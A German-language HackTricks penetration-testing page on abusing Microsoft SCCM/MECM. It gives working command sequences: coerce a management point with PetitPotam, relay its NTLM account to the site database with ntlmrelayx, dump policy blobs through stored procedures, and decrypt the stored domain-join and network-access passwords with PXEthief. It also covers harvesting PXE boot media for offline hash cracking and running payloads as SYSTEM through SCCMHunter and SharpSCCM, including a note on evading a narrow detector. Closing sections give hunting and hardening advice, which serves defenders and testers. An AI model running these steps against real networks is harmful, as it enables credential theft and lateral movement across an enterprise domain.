# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM-Missbrauch: Richtliniengeheimnisse und Clientausführung

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Kurzfassung
Indem Sie einen **System Center Configuration Manager (SCCM) Management Point (MP)** dazu zwingen, sich über SMB/RPC zu authentifizieren, und dieses NTLM-Computerkonto an die **Standortdatenbank (MSSQL)** **weiterleiten** , erhalten Sie die Berechtigungen `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Mit diesen Rollen können Sie eine Reihe gespeicherter Prozeduren aufrufen, die **Operating System Deployment (OSD)** -Richtlinienblobs offenlegen (Anmeldedaten des Network Access Account, Task-Sequence-Variablen usw.).  Die Blobs sind hexadezimal codiert/verschlüsselt, lassen sich jedoch mit **PXEthief** dekodieren und entschlüsseln, sodass Geheimnisse im Klartext vorliegen.<sup>[[2]](#references)</sup>

Ablauf auf hoher Ebene:
1. MP und Standortdatenbank ermitteln ↦ nicht authentifizierter HTTP-Endpunkt `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Starten `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. MP mithilfe von **PetitPotam**, PrinterBug, DFSCoerce usw. zur Authentifizierung zwingen.
4. Über den SOCKS-Proxy mit `mssqlclient.py -windows-auth` als weitergeleitetes Konto **<DOMAIN>\\<MP-host>$** verbinden.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (oder `MP_GetPolicyBodyAfterAuthorization`)
6. BOM `0xFFFE` entfernen, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Geheimnisse wie `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` usw. werden wiederhergestellt, ohne PXE oder Clients anzufassen.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Nicht authentifizierte MP-Endpunkte aufzählen
Die ISAPI-Erweiterung **GetAuth.dll** des MP stellt mehrere Parameter bereit, für die keine Authentifizierung erforderlich ist (sofern die Site nicht ausschließlich PKI verwendet):<sup>[[1]](#references)</sup>

| Parameter | Zweck |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Liefert den öffentlichen Schlüssel des Site-Signaturzertifikats sowie die GUIDs der Geräte **All Unknown Computers** für *x86* / *x64* . |
| `MPLIST` | Listet alle Management Points der Site auf. |
| `SITESIGNCERT` | Liefert das Signaturzertifikat der Primary Site (ermöglicht die Identifizierung des Site-Servers ohne LDAP). |

Ermitteln Sie die GUIDs, die bei späteren Datenbankabfragen als **clientID** dienen:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Das MP-Computerkonto an MSSQL weiterleiten
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Wenn die erzwungene Authentifizierung ausgelöst wird, sollte etwa Folgendes angezeigt werden:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. OSD-Richtlinien mithilfe gespeicherter Prozeduren ermitteln
Über den SOCKS-Proxy verbinden (Standardport 1080):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Zur **CM_<SiteCode>** -Datenbank wechseln (den 3-stelligen Standortcode verwenden, z. B. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  GUIDs unbekannter Computer finden (optional)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Zugewiesene Richtlinien auflisten
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Jede Zeile enthält `PolicyAssignmentID`, `Body` (hex), `PolicyID`, `PolicyVersion`.

Konzentrieren Sie sich auf folgende Richtlinien:
* **NAAConfig**  – Anmeldedaten des Netzwerkzugriffskontos
* **TS_Sequence** – Variablen der Tasksequenz (OSDJoinAccount/Password)
* **CollectionSettings** – Kann Run-as-Konten enthalten

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Vollständigen Inhalt abrufen
Wenn Sie bereits `PolicyID` und `PolicyVersion` haben, können Sie die Anforderung von clientID umgehen, indem Sie Folgendes verwenden:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> WICHTIG: Erhöhen Sie in SSMS „Maximum Characters Retrieved“ (>65535), andernfalls wird der Blob abgeschnitten.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Blob dekodieren und entschlüsseln
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Beispiel für wiederhergestellte Geheimnisse:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Relevante SQL-Rollen und -Prozeduren
Nach dem Relay wird die Anmeldung zugeordnet zu:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Diese Rollen gewähren Dutzende von EXEC-Berechtigungen. Die wichtigsten, die bei diesem Angriff verwendet werden, sind:

| Gespeicherte Prozedur | Zweck |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Richtlinien auflisten, die einem `clientID` zugewiesen sind. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Den vollständigen Richtlinieninhalt zurückgeben. |
| `MP_GetListOfMPsInSiteOSD` | Wird über den Pfad `MPKEYINFORMATIONMEDIA` zurückgegeben. |

Die vollständige Liste können Sie mit Folgendem anzeigen:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXE-Bootmedien auslesen (SharpPXE)
* **PXE-Antwort über UDP/4011**: Senden Sie eine PXE-Startanforderung an einen für PXE konfigurierten Verteilungspunkt. Die proxyDHCP-Antwort gibt Startpfade wie `SMSBoot\\x64\\pxe\\variables.dat` (verschlüsselte Konfiguration) und `SMSBoot\\x64\\pxe\\boot.bcd` sowie optional einen verschlüsselten Schlüsselblock preis.<sup>[[4]](#references)</sup>
* **Startartefakte per TFTP abrufen**: Verwenden Sie die zurückgegebenen Pfade, um `variables.dat` per TFTP (ohne Authentifizierung) herunterzuladen. Die Datei ist klein (einige KB) und enthält die verschlüsselten Medienvariablen.
* **Entschlüsseln oder knacken**:
  - Enthält die Antwort den Entschlüsselungsschlüssel, übergeben Sie ihn an **SharpPXE** , um `variables.dat` direkt zu entschlüsseln.
  - Wird kein Schlüssel bereitgestellt (PXE-Medien sind durch ein benutzerdefiniertes Passwort geschützt), gibt SharpPXE einen **mit Hashcat kompatiblen** Hash `$sccm$aes128$...` für das Offline-Knacken aus. Stellen Sie anschließend das Passwort wieder her und entschlüsseln Sie die Datei.
* **Entschlüsseltes XML analysieren**: Die Klartextvariablen enthalten SCCM-Bereitstellungsmetadaten (**URL des Verwaltungspunkts**, **Standortcode**, Medien-GUIDs und weitere Kennungen). SharpPXE analysiert sie und gibt einen sofort ausführbaren **SharpSCCM** -Befehl aus, bei dem die GUID-, PFX- und Standortparameter für die weitere Ausnutzung bereits ausgefüllt sind.
* **Voraussetzungen**: Es ist lediglich Netzwerkzugriff auf den PXE-Listener (UDP/4011) und TFTP erforderlich; lokale Administratorrechte werden nicht benötigt.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. SCCM-Clientausführung für laterale Bewegung

Dies ist ein **Missbrauch legitimer Berechtigungen zur Bereitstellung**, keine nicht authentifizierte SCCM-Schwachstelle: Der Akteur muss bereits über eine Rolle verfügen, mit der Anwendungen bereitgestellt oder Clientskripts erstellt und genehmigt werden können (oder eine Komponente bzw. ein Konto mit diesen Rechten kontrollieren). Die resultierende Ausführung kann als angemeldeter Benutzer oder als `SYSTEM` erfolgen, wodurch eine kompromittierte SCCM-Steuerungsebene zu einem Angriffsmittel mit großen Auswirkungen für die laterale Bewegung wird.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Clientskripts mit SCCMHunter

Nachdem Sie mit [SCCMHunter](https://github.com/garrettfoster13/sccmhunter) eine Verbindung zum Standortserver hergestellt haben, lösen Sie das Ziel in seine SCCM-Ressourcen-ID auf, wechseln Sie in dessen Kontext und übermitteln Sie ein PowerShell-Skript. Das Tool kann das temporäre SCCM-Skript erstellen, genehmigen, ausführen, das Ergebnis abrufen und es entfernen; an Standorten, an denen Autoren ihr eigenes Skript nicht genehmigen dürfen, sind separate Genehmigungsdaten erforderlich.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Die übliche Abstammung auf der Clientseite ist `CcmExec.exe -> PowerShell.exe`. Schreibt das Skript über `$env:USERPROFILE` und landet das Ergebnis unter `C:\Windows\System32\config\systemprofile`, war als Ausführungskontext `SYSTEM` ausgewählt.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Anwendungsbereitstellung mit SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) kann für ein Gerät eine temporäre Anwendung/Bereitstellung erstellen und einen Befehl, einen lokalen Pfad oder einen UNC-Pfad ausführen. `-s` wählt den Kontext `SYSTEM`; ohne diese Option verwendet `exec` standardmäßig den angemeldeten Benutzer. Der Pfad muss für das ausgewählte Ziel bzw. den ausgewählten Kontext bereits erreichbar sein.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Die Anwendungsausführung weist eine andere Abstammung auf als die Clientskriptfunktion. `CcmExec.exe` empfängt die Richtlinie und verwendet `CITaskMgr.dll`, um eine asynchrone lokale WMI-Anforderung zu übermitteln; der bereits laufende `WmiPrvSE.exe`-Prozess, in dem der SCCM-Anbieter gehostet wird, erstellt den Prozess. Daher entgeht die Ausführung über die Anwendungsbereitstellung einem Detektor, der auf `CcmExec.exe -> PowerShell.exe` beschränkt ist.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Die Anforderung enthält `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` und `SessionId`. `AppProvider.dll` liest diese Eingaben, löst das Bereitstellungs-Synclet auf und gelangt zu `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; Der SCCM-Wrapper in `ccmcore.dll` erstellt anschließend den Prozess. Das erklärt, warum `WmiPrvSE.exe` und nicht `CcmExec.exe` als übergeordneter Prozess der Payload aufgezeichnet wird.<sup>[[7]](#references)</sup>

> **Hinweis zum Reverse Engineering:** Teilen Sie bei einem 64-Bit-COM-Aufruf, der als `(**(code **)(*services + 0xc8))(services, ...)` dekompiliert wurde, den Byte-Offset durch die Zeigergröße: `0xc8 / 8 = 25`. Die Zuordnung von Slot 25 in `IWbemServices` identifiziert `ExecMethodAsync`, das sofort zurückkehrt, während WMI die Anforderung an den Anbieter weiterleitet.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Jagd auf Anwendungs- und Paketausführung

Korrelieren Sie **Modulladevorgänge mit der Prozesserstellung**, statt sich nur auf übergeordnete Prozessnamen zu verlassen. Wenn die Sysmon-Telemetrie für das Laden von Images aktiviert ist, suchen Sie nach Instanzen von `WmiPrvSE.exe`, die `C:\Windows\CCM\AppProvider.dll` laden, und verknüpfen Sie anschließend die `ProcessGuid` dieses Prozesses mit späteren Prozesserstellungsereignissen, deren `ParentProcessGuid` übereinstimmt. Gruppieren Sie das untergeordnete Image und die Befehlszeile über alle Endpunkte hinweg: Eine Nutzlast, die nur auf wenigen Clients vorkommt, sollte höher priorisiert werden als ein häufiger Bereitstellungsstarter. Seltenheit ist ein heuristisches Merkmal, kein Beweis – legitime einmalige Bereitstellungen gibt es, und ein Angreifer kann eine breite Bereitstellung vornehmen.<sup>[[7]](#references)</sup>

Berücksichtigen Sie bei der Ermittlung der Basislinie folgende blinde Flecken:<sup>[[7]](#references)</sup>

- Eine x86-Anwendung kann `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` erzeugen, statt direkt einen Anwendungsprozess zu starten.
- Eine **Paket** bereitstellung kann `WmiPrvSE.exe` vollständig umgehen: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Bei einer Anwendungsbereitstellung kann PowerShell absichtlich gestartet werden, wodurch `WmiPrvSE.exe -> PowerShell.exe` entsteht; die PowerShell-Skriptblockprotokollierung (Ereignis-ID `4104`) ist weiterhin nützlich, um den Skriptinhalt wiederherzustellen.

Erfassen Sie auf Clients `C:\Windows\CCM\Logs\AppEnforce.log`, um Details zur Durchsetzung von Anwendungsinstallationen und -deinstallationen zu erhalten. `execmgr.log` protokolliert dagegen Pakete und Tasksequenzen. Berücksichtigen Sie bei der Suche über Anwendungs- und Paketbereitstellungspfade hinweg daher beide Protokolle.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Erkennung und Härtung
1. **MP-Anmeldungen überwachen** – meldet sich ein MP-Computerkonto von einer IP-Adresse an, die nicht zu seinem Host gehört, deutet das auf ein Relay hin.<sup>[[1]](#references)</sup>
2. Aktivieren Sie **Extended Protection for Authentication (EPA)** für die Standortdatenbank (`PREVENT-14`).
3. Deaktivieren Sie ungenutztes NTLM, erzwingen Sie SMB-Signierung und beschränken Sie RPC (
   dieselben Maßnahmen zur Abwehr von `PetitPotam`/`PrinterBug`).
4. Sichern Sie die Kommunikation zwischen MP und DB mit IPSec / gegenseitigem TLS ab.
5. **PXE-Angriffsfläche einschränken** – beschränken Sie UDP/4011 und TFTP per Firewall auf vertrauenswürdige VLANs, verlangen Sie PXE-Passwörter und richten Sie einen Alarm für TFTP-Downloads von `SMSBoot\\*\\pxe\\variables.dat` ein.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Siehe auch
* Grundlagen von NTLM-Relays:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Missbrauch von MSSQL und Post-Exploitation:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen
- [1] [Ich möchte mit Ihrem Manager sprechen: Geheimnisse durch Management-Point-Relays stehlen](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 und ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Aufdecken der SCCM-Anwendungsausführung](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync-Methode](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Protokolldateireferenz – Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
